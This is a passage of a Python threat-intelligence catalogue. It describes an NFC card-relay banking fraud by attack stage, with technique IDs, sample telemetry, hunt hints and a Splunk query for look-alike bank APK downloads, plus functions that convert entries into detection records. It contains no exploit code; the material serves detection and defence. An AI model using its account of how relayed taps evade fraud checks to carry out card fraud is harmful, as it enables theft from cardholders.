                        "prime_sectors": ["banking_finance"]},
             "practical": {"artifacts": [], "telemetry": [{"source": "edr", "line": "MTD: accessibility service enabled for com.banksecure.verify"}]},
             "hunt_hints": ["Accessibility services enabled for newly installed apps"]},
            {"stage": "c2_lateral", "techniques": _t("T1437.001", "Application Layer Protocol: Web Protocols", "T1641", "Data Manipulation"),
             "theory": {"how": "Card APDU exchanges are relayed through the operator's server to an accomplice's rooted phone, which "
                               "emulates the card at a terminal or ATM.",
                        "why_missed": "To the terminal it is a genuine card-present tap with the correct PIN.",
                        "prime_sectors": ["banking_finance", "retail"]},
             "practical": {"artifacts": [], "telemetry": [{"source": "web", "line": "Relay server 203.0.113.19:5566 TLS, sessions bursty, 40-200 bytes per frame"}]},
             "hunt_hints": ["Mobile devices on the corporate network talking to raw IPs on uncommon ports"]},
            {"stage": "impact_exfil", "techniques": _t("T1657", "Financial Theft"),
             "theory": {"how": "Cash is withdrawn within minutes, often across borders, before the victim realises the card was relayed.",
                        "why_missed": "Correct PIN plus card-present: standard fraud rules approve it unless the location is checked "
                                      "against the cardholder's phone.",
                        "prime_sectors": ["banking_finance"]},
             "practical": {"artifacts": [], "telemetry": [{"source": "web", "line": "Card 4471 contactless ATM withdrawal 400 EUR, terminal 900 km from the cardholder's last app login 6 min earlier"}]},
             "hunt_hints": ["Contactless ATM withdrawals far from the cardholder's recent mobile-app geolocation"]},
        ],
        "hunt_queries": [
            {"category": "proxy", "language": "spl", "title": "APK downloads from look-alike bank domains",
             "body": "{src:proxy} earliest=-7d uri_path=\"*.apk\" (url=\"*bank*\" AND (url=\"*verify*\" OR url=\"*secure*\"))\n| stats count values(url) BY src_ip http_user_agent"},
        ],
        "telemetry_categories": ["proxy", "mobile_mdm"],
    },
]

BY_SLUG = {e["slug"]: e for e in ENTRIES}


def summary(e: dict) -> dict:
    return {k: e[k] for k in ("slug", "title", "summary", "cves", "sectors", "severity", "first_seen", "status")} | {
        "techniques": sorted({t["id"] for s in e["stages"] for t in s["techniques"]})}


def detail(e: dict) -> dict:
    return {**summary(e), "references": e["references"], "technologies": e["technologies"], "actors": e["actors"],
            "stages": [{**s, "label": dict(STAGES)[s["stage"]]} for s in e["stages"]], "hunt_queries": e["hunt_queries"]}


def to_active_threat(e: dict) -> dict:
    """ActiveThreat fields for "Operationalize in Threat Radar"."""
    from .radar import LOG_CATEGORIES

    impact = next(s for s in e["stages"] if s["stage"] == "impact_exfil")
    init = next(s for s in e["stages"] if s["stage"] == "initial_access")
    tele = [{"id": f"RT-{i}", "category": c, "required": i == 1, "sourcetypes": [], "event_ids": [], "fields": [],
             "hunt_indicators": [h for s in e["stages"] for h in s["hunt_hints"]][:6] if i == 1 else [],
             "fallbacks": []} for i, c in enumerate(e["telemetry_categories"], 1) if c in LOG_CATEGORIES]
    return {
        "id": f"AL-{e['slug']}"[:64], "title": e["title"], "cves": e["cves"], "severity": e["severity"],
        "exploitation_status": ["active_exploit"], "affected_technologies": e["technologies"],
        "detail": {"affected_versions": [], "attacker_capability": init["techniques"][0]["name"],
                   "business_risk": impact["theory"]["how"], "blast_radius_summary": e["summary"],
                   "attack_vectors": [f"{t['id']} {t['name']}" for t in init["techniques"]], "fix": "",
                   "target_sectors": e["sectors"], "actors": e["actors"], "required_telemetry": tele,
                   "queries": [{"id": f"Q{i}", **q} for i, q in enumerate(e["hunt_queries"], 1)],
                   "prerequisites": [], "source": {"attack_lab": e["slug"]}},
    }
